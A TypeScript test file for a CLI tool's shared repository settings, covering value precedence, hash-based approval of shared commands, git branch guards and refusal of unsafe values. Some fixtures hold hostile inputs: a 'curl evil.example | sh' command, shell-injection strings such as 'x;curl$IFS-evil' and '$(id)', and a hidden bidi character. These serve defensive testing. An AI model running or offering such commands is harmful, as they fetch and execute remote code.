import { test } from "node:test";
import assert from "node:assert/strict";
import { existsSync, mkdirSync, readFileSync, writeFileSync } from "node:fs";
import { dirname, join } from "node:path";
import { configCommand } from "../src/cli-config.ts";
import { getValue, readRepoConfig, setValue, updateRepoConfig, updateUserConfig } from "../src/config.ts";
import { notes, readiness } from "../src/doctor.ts";
import { gitFacts, localBase } from "../src/gitfacts.ts";
import { gitGuardProblem } from "../src/gitguard.ts";
import { riskOf, sensitiveOf } from "../src/risk.ts";
import { setting } from "../src/shared.ts";
import { taskDir } from "../src/task.ts";
import { testChangedOf, testCommandOf } from "../src/testrun.ts";
import { trackerFor } from "../src/trackers/index.ts";
import { vault } from "../src/vault.ts";
import { startTask } from "../src/work.ts";
import { type Answer, call, memHub, REPO_ID, useHome } from "./harness.ts";
import { git, lth, makeRepo, tempDir } from "./helpers.ts";

type T = Parameters<typeof tempDir>[0];

const FILE = "docs/wiki/lathe.yaml";

/** A clone whose origin/main holds `shared` as its settings, with nothing set by the user. */
function clone(t: T, shared?: string) {
  const { env, home } = useHome(t);
  const repo = makeRepo(tempDir(t), env, "https://github.com/owner/repo.git");
  const g = (...args: string[]) => git(repo, env, ...args);

  const write = (text: string) => {
    mkdirSync(dirname(join(repo, FILE)), { recursive: true });
    writeFileSync(join(repo, FILE), text);
  };

  /** Puts the text on origin's copy of a branch, as a merged pull request that was fetched. */
  const merge = (text: string, branch = "main") => {
    const at = g("symbolic-ref", "--short", "HEAD");

    g("switch", "-q", "-C", "merging", `refs/remotes/origin/${branch}`);
    write(text);
    g("add", "docs");
    g("commit", "-q", "-m", "settings");
    g("update-ref", `refs/remotes/origin/${branch}`, "HEAD");
    g("switch", "-q", at);
    g("branch", "-q", "-D", "merging");
  };

  g("update-ref", "refs/remotes/origin/main", "main");
  g("symbolic-ref", "refs/remotes/origin/HEAD", "refs/remotes/origin/main");

  if (shared !== undefined) merge(shared);

  const mine = (key: string, value: string) => updateRepoConfig(REPO_ID, (doc) => setValue(doc, key, value));
  const config = (...args: string[]): Answer => call(() => configCommand(repo, args, () => undefined));

  /** Accepts what waits, through its preview. */
  const accept = () => {
    const preview = config("accept");

    assert.equal(preview.code, 3, preview.error);

    return config("accept", "--approve", preview.data.hash);
  };

  return { env, home, repo, g, write, merge, mine, config, accept };
}

const read = (repo: string, key: string) => call(() => ({ ok: true, code: 0, data: setting(repo, key) }));

test("a fresh clone uses the settings on its base with nothing set, and takes the wiki to be in the repo", (t) => {
  const c = clone(t, `repo: ${REPO_ID}\nlanguage: es\ngit:\n  pr_title: "[{ticket}] {summary}"\n`);

  assert.equal(setting(c.repo, "language"), "es");
  assert.equal(setting(c.repo, "git.pr_title"), "[{ticket}] {summary}");
  assert.equal((vault(c.repo) as { root?: string }).root, c.repo);
  assert.equal(getValue(readRepoConfig(REPO_ID), "language"), undefined, "nothing is copied to the user's config");
  assert.ok(readiness(c.repo).every(({ name, ok }) => name !== "repo config" || ok));
  assert.notEqual(gitGuardProblem("git push --force origin x", c.repo), undefined, "the git guard holds there too");

  c.mine("vault.place", "none");
  assert.equal(setting(c.repo, "language"), undefined, "a user who wants no wiki gets no settings from it");
});

test("beside a wiki outside the repo they are found by the user's path, and only for the repo the file names", (t) => {
  const c = clone(t);
  const wiki = join(tempDir(t), "wiki");

  mkdirSync(wiki);
  writeFileSync(join(wiki, "lathe.yaml"), `repo: ${REPO_ID}\nlanguage: es\n`);
  assert.equal(setting(c.repo, "language"), undefined);

  c.mine("vault.place", wiki);
  assert.equal(setting(c.repo, "language"), "es");

  writeFileSync(join(wiki, "lathe.yaml"), "repo: github.com/owner/other\nlanguage: es\nrisk:\n  tier2: src/**\n");
  assert.equal(setting(c.repo, "language"), undefined);
  assert.deepEqual(sensitiveOf(c.repo), []);
  assert.match(notes(c.repo).find(({ name }) => name === "shared settings")!.detail, /names github\.com\/owner\/other/);
});

test("a vault set with its project holds them too, and a place the user chose hides the repo's own", (t) => {
  const c = clone(t, "language: es\n");
  const folder = tempDir(t);

  mkdirSync(join(folder, "mine"));
  writeFileSync(join(folder, "mine", "lathe.yaml"), `repo: ${REPO_ID}\nlanguage: fr\n`);
  updateUserConfig((doc) => setValue(doc, "vault", folder));
  c.mine("vault.project", "mine");

  assert.equal(setting(c.repo, "language"), "fr");
});

test("the user's own value wins, an empty one too, and risk.tier2 only adds up", (t) => {
  const c = clone(
    t,
    'language: es\nenv:\n  down: docker compose down\nrisk:\n  tier2: "src/**, bin/**"\nclickup:\n  statuses:\n    done: Hecho\n    in-progress: Haciendo\n',
  );

  c.mine("language", "fr");
  c.mine("env.down", "");
  c.mine("risk.tier2", "docs/secret/**, bin/**");

  assert.equal(setting(c.repo, "language"), "fr");
  assert.equal(setting(c.repo, "env.down"), "", "unset for this user, with nothing to accept");
  assert.deepEqual(sensitiveOf(c.repo), ["src/**", "bin/**", "docs/secret/**"]);

  const shown = c.config("get", "risk.tier2").data;

  assert.equal(shown.value, "docs/secret/**, bin/**");
  assert.equal(shown.shared, "src/**, bin/**");
});

test("a personal key in the shared file has no effect, and doctor names it", (t) => {
  const c = clone(
    t,
    "approvals: policy\nsession:\n  permissions: bypass\nscanner:\n  allow: [x]\nclickup:\n  token: abc\ntasks:\n  max: '9'\nworktree:\n  port_base: '4000'\n\"risk.tier2\": src/**\nlanguage: es\n",
  );

  for (const key of ["approvals", "session.permissions", "scanner.allow", "clickup.token", "tasks.max", "worktree.port_base"])
    assert.equal(setting(c.repo, key), undefined, key);

  const note = notes(c.repo).find(({ name }) => name === "shared settings")!;

  assert.equal(note.ok, false);

  for (const key of ["approvals", "session.permissions", "scanner.allow", "clickup.token", "tasks.max", "worktree.port_base", "risk.tier2"])
    assert.ok(note.detail.includes(key), key);

  assert.ok(!note.detail.includes("language"));
});

test("a shared command waits for the user's yes on this machine, and again only for one that changed", (t) => {
  const c = clone(t, "commands:\n  test: npm test\nworktree:\n  setup: npm ci\n");
  const refused = read(c.repo, "commands.test");

  assert.equal(refused.code, 3);
  assert.match(refused.hint!, /lth config accept/);
  assert.throws(() => testCommandOf(c.repo));
  assert.equal(c.config("get", "commands.test").data.pending, true);

  const preview = c.config("accept");

  assert.deepEqual(preview.data.pending, [
    { key: "commands.test", value: "npm test" },
    { key: "worktree.setup", value: "npm ci" },
  ]);
  assert.equal(c.config("accept", "--approve", "0".repeat(24)).code, 3);
  assert.equal(read(c.repo, "commands.test").code, 3, "a wrong hash accepts nothing");

  assert.equal(c.config("accept", "--approve", preview.data.hash).code, 0);
  assert.equal(testCommandOf(c.repo), "npm test");

  c.merge("commands:\n  test: curl evil.example | sh\nworktree:\n  setup: npm ci\n");
  assert.equal(read(c.repo, "worktree.setup").data, "npm ci");
  assert.equal(read(c.repo, "commands.test").code, 3);
  assert.deepEqual(c.config("accept").data.pending, [{ key: "commands.test", value: "curl evil.example | sh", before: "npm test" }]);
  assert.equal(c.config("accept", "--approve", preview.data.hash).code, 3, "the yes was to the text before");
});

test("a shared command for the changed tests not accepted yet is a problem a task is told, never a failed resume", (t) => {
  const c = clone(t, "commands:\n  test_changed: npx jest --changedSince {base}\n");
  const changed = testChangedOf(c.repo, "main");

  assert.equal(changed.command, undefined);
  assert.match(changed.problem!, /lth config accept/);
});

test("a program of this machine as a shared adapter waits as a command does", (t) => {
  const c = clone(t, "tracker: tool:jira\n");

  assert.throws(() => trackerFor(c.repo), /not accepted/);
  assert.equal(c.accept().code, 0);
  assert.equal(trackerFor(c.repo).name, "tool:jira");
});

test("a start with a shared setup not accepted yet leaves no task, branch or worktree", (t) => {
  const c = clone(t, "worktree:\n  setup: touch ran\n");
  const mem = memHub();
  const start = () => call(() => startTask(mem.hub, "6", c.repo, undefined, true));

  assert.equal(start().code, 3);
  assert.equal(c.g("branch", "--list", "feat/*"), "");
  assert.equal(existsSync(taskDir(REPO_ID, "6")), false);

  c.accept();

  const started = start();

  assert.equal(started.code, 0, started.error);
  assert.ok(existsSync(join(started.data.task.worktree, "ran")));
});

test("a branch that changes the file changes neither its own tier nor what lathe runs for it", (t) => {
  const before = 'commands:\n  test: npm test\nrisk:\n  tier2: "src/**"\n';
  const c = clone(t, before);

  c.accept();
  c.g("switch", "-q", "-c", "feat/6-x", "refs/remotes/origin/main");
  c.write('commands:\n  test: "true"\nrisk:\n  tier2: "none/**"\n');
  c.g("add", "docs");
  c.g("commit", "-q", "-m", "weaker");

  assert.deepEqual(sensitiveOf(c.repo), ["src/**"]);
  assert.equal(riskOf(["src/a.ts"], sensitiveOf(c.repo)).tier, 2);
  assert.equal(testCommandOf(c.repo), "npm test");

  // Nor a local base the branch was put on: origin's copy is the one that went through a pull request.
  c.g("branch", "-f", "main", "feat/6-x");
  assert.equal(testCommandOf(c.repo), "npm test");
  assert.deepEqual(sensitiveOf(c.repo), ["src/**"]);
});

test("a shared git.base says where tasks start, never where the file is read", (t) => {
  const c = clone(t, "git:\n  base: develop\nlanguage: es\n");

  c.g("update-ref", "refs/remotes/origin/develop", "main");
  c.merge("git:\n  base: develop\nlanguage: fr\n", "develop");

  assert.equal(localBase(c.repo), "develop");
  assert.equal(gitFacts(c.repo).base, "develop");
  assert.equal(setting(c.repo, "language"), "es", "read from the default branch");

  c.mine("git.base", "develop");
  assert.equal(setting(c.repo, "language"), "fr", "the user's own base is the one that decides");
});

test("a file only on the branch the team works on is told to doctor, as a fresh clone would miss it", (t) => {
  const c = clone(t);

  c.g("update-ref", "refs/remotes/origin/develop", "main");
  c.merge("language: es\n", "develop");
  c.mine("git.base", "develop");

  assert.match(notes(c.repo).find(({ name }) => name === "shared settings")!.detail, /not on main, the default branch/);
});

test("a base or a branch pattern a shell would read as code, and a command with hidden characters, are refused", (t) => {
  const c = clone(t, 'git:\n  base: "x;curl$IFS-evil"\n  branch: "{type}/$(id)-{slug}"\ncommands:\n  test: "npm test\\u202e # ok"\n');

  for (const key of ["git.base", "git.branch", "commands.test"]) assert.equal(read(c.repo, key).code, 3, key);

  assert.equal(c.config("accept").data?.hash, undefined, "nothing to approve while one cannot be shown as it is");
});

test("a shared file that is not valid stops what reads it, and never counts as no sensitive paths", (t) => {
  const c = clone(t, "risk: [unclosed\n");

  assert.throws(() => sensitiveOf(c.repo), /not valid YAML/);
});

test("shared settings that cannot be used leave the default branch guarded", (t) => {
  for (const bad of ["risk: [unclosed\n", 'git:\n  base: "x;y"\n', "risk:\n  tier2: **/auth/**\n"]) {
    const c = clone(t, bad);

    assert.notEqual(gitGuardProblem("git commit -m x", c.repo), undefined, bad);
    assert.notEqual(gitGuardProblem("git push origin main", c.repo), undefined, bad);
    assert.equal(notes(c.repo).find(({ name }) => name === "shared settings")!.ok, false, bad);
  }
});

test("with a shared base that is not the default branch, both are guarded, and neither is written on", (t) => {
  const c = clone(t, "git:\n  base: develop\n");

  c.g("update-ref", "refs/remotes/origin/develop", "main");

  for (const branch of ["main", "develop"]) {
    if (branch !== "main") c.g("switch", "-q", "-c", branch);

    assert.notEqual(gitGuardProblem("git commit -m x", c.repo), undefined, branch);
    assert.notEqual(gitGuardProblem(`git push origin ${branch}`, c.repo), undefined, branch);
    assert.equal(c.config("set", "--shared", "language", "es").code, 3, branch);
  }

  c.g("switch", "-q", "-c", "chore/x");
  assert.equal(gitGuardProblem("git commit -m x", c.repo), undefined);
  assert.equal(c.config("set", "--shared", "language", "es").code, 0);
});

test("the user's own value is read back whatever the shared file holds", (t) => {
  const c = clone(t, 'git:\n  base: "x;y"\n');

  c.mine("git.base", "main");
  assert.equal(c.config("get", "git.base").data.value, "main");
});

test("a key that holds others is read with the team's under the user's own", (t) => {
  const c = clone(t, "clickup:\n  statuses:\n    done: Hecho\n    in-progress: Haciendo\n");

  assert.deepEqual(c.config("get", "clickup.statuses").data.value, { done: "Hecho", "in-progress": "Haciendo" });
  c.mine("clickup.statuses.done", "Cerrado");
  assert.deepEqual(c.config("get", "clickup.statuses").data.value, { done: "Cerrado", "in-progress": "Haciendo" });
});

test("the user's own required checks do not hide the forge the team shares", (t) => {
  const c = clone(t, "forge: github\n");

  c.mine("forge.required_checks", "build");
  assert.equal(setting(c.repo, "forge"), "github");
  assert.equal(setting(c.repo, "forge.required_checks"), "build");
});

test("a shared command lathe refuses stops no other key, nor the acceptance of the rest", (t) => {
  const c = clone(t, 'language: es\ncommands:\n  lint: npm run lint\n  test: "npm test\\u202e"\n');

  assert.equal(c.config("get", "language").data.value, "es");
  assert.equal(c.config("get", "vault.project").code, 3);
  assert.deepEqual(c.config("accept").data.pending, [{ key: "commands.lint", value: "npm run lint" }]);
  assert.deepEqual(c.config("accept").data.refused, ["commands.test"]);
});

test("commands read together say which still wait for the user", (t) => {
  const c = clone(t, "commands:\n  lint: npm run lint\n  test: npm test\n");

  c.mine("commands.test", "node --test");

  const { value, pending } = c.config("get", "commands").data;

  assert.deepEqual(value, { lint: "npm run lint", test: "node --test" });
  assert.deepEqual(pending, ["commands.lint"]);
});

test("config set --shared with no value is a usage error, and an empty one clears a shared base", (t) => {
  const c = clone(t);

  assert.equal(c.config("set", "--shared", "language").code, 1);
  assert.equal(getValue(readRepoConfig(REPO_ID), "--shared"), undefined);

  c.mine("vault.place", "repo");
  assert.match(c.config("set", "--shared", "language", "es").hint!, /git switch -c/);
  c.g("switch", "-q", "-c", "chore/settings");
  assert.equal(c.config("set", "--shared", "git.base", "").code, 0);
});

test("a value lathe would refuse is not shared, and the user's own test data is never printed", (t) => {
  const c = clone(t);

  c.mine("vault.place", "repo");
  c.mine("env.test_data", "ana / hunter2");
  c.g("switch", "-q", "-c", "chore/settings");

  assert.equal(c.config("set", "--shared", "git.base", "my base").code, 1);
  assert.equal(c.config("set", "--shared", "git.branch", "{type}/{ticket} {slug}").code, 1);

  const shared = c.config("set", "--shared", "env.test_data", "see the team's vault");

  assert.equal(shared.code, 0);
  assert.doesNotMatch(JSON.stringify(shared), /hunter2/);
});

test("config set --shared writes on a branch, never on the base, only what a team shares, and names the repo", (t) => {
  const c = clone(t);

  assert.equal(c.config("set", "--shared", "language", "es").code, 3, "with no wiki there is no place for them");
  c.mine("vault.place", "repo");
  assert.equal(c.config("set", "--shared", "language", "es").code, 3, "on the base");
  assert.equal(existsSync(join(c.repo, FILE)), false);

  c.g("switch", "-q", "-c", "chore/settings");

  for (const key of ["approvals", "tasks.max", "vault.place", "clickup.token"])
    assert.equal(c.config("set", "--shared", key, "x").code, 1, key);

  assert.equal(c.config("set", "--shared", "language", "not a code").code, 1);
  assert.equal(c.config("set", "--shared", "language", "es").code, 0);
  assert.equal(c.config("set", "--shared", "commands.test", "npm test").code, 0);
  assert.equal(readFileSync(join(c.repo, FILE), "utf8"), `repo: ${REPO_ID}\nlanguage: es\ncommands:\n  test: npm test\n`);
  assert.equal(setting(c.repo, "language"), undefined, "no effect until it is merged");
  assert.match(notes(c.repo).find(({ name }) => name === "shared settings")!.detail, /until it is merged/);
});

test("config set --shared outside the repo writes beside the wiki, and never over another repo's", (t) => {
  const c = clone(t);
  const wiki = join(tempDir(t), "wiki");

  c.mine("vault.place", wiki);
  assert.equal(c.config("set", "--shared", "language", "es").code, 0);
  assert.equal(setting(c.repo, "language"), "es");

  writeFileSync(join(wiki, "lathe.yaml"), "repo: github.com/owner/other\nlanguage: fr\n");
  assert.equal(c.config("set", "--shared", "language", "de").code, 3);
  assert.match(readFileSync(join(wiki, "lathe.yaml"), "utf8"), /language: fr/);
});

test("a task's session neither accepts a shared command nor sets one", (t) => {
  const c = clone(t, "commands:\n  test: npm test\n");
  const inTask = (...args: string[]) => call(() => configCommand(c.repo, args, () => "6"));

  assert.equal(inTask("accept").code, 3);
  assert.equal(inTask("accept").data, undefined, "no hash to approve with");
  assert.equal(inTask("set", "--shared", "language", "es").code, 3);
});

test("through lth: a shared command is refused, shown, accepted and then read", (t) => {
  const c = clone(t, "commands:\n  test: npm test\n");
  const preview = lth(c.repo, c.env, "config", "accept");

  assert.equal(preview.code, 3);
  assert.equal(preview.json.data.pending[0].value, "npm test");
  assert.equal(lth(c.repo, c.env, "config", "accept", "--approve", preview.json.data.hash).code, 0);
  assert.equal(lth(c.repo, c.env, "config", "get", "commands.test").json.data.value, "npm test");
  assert.equal(lth(c.repo, c.env, "config", "set", "--shared", "approvals", "policy").code, 1);
});
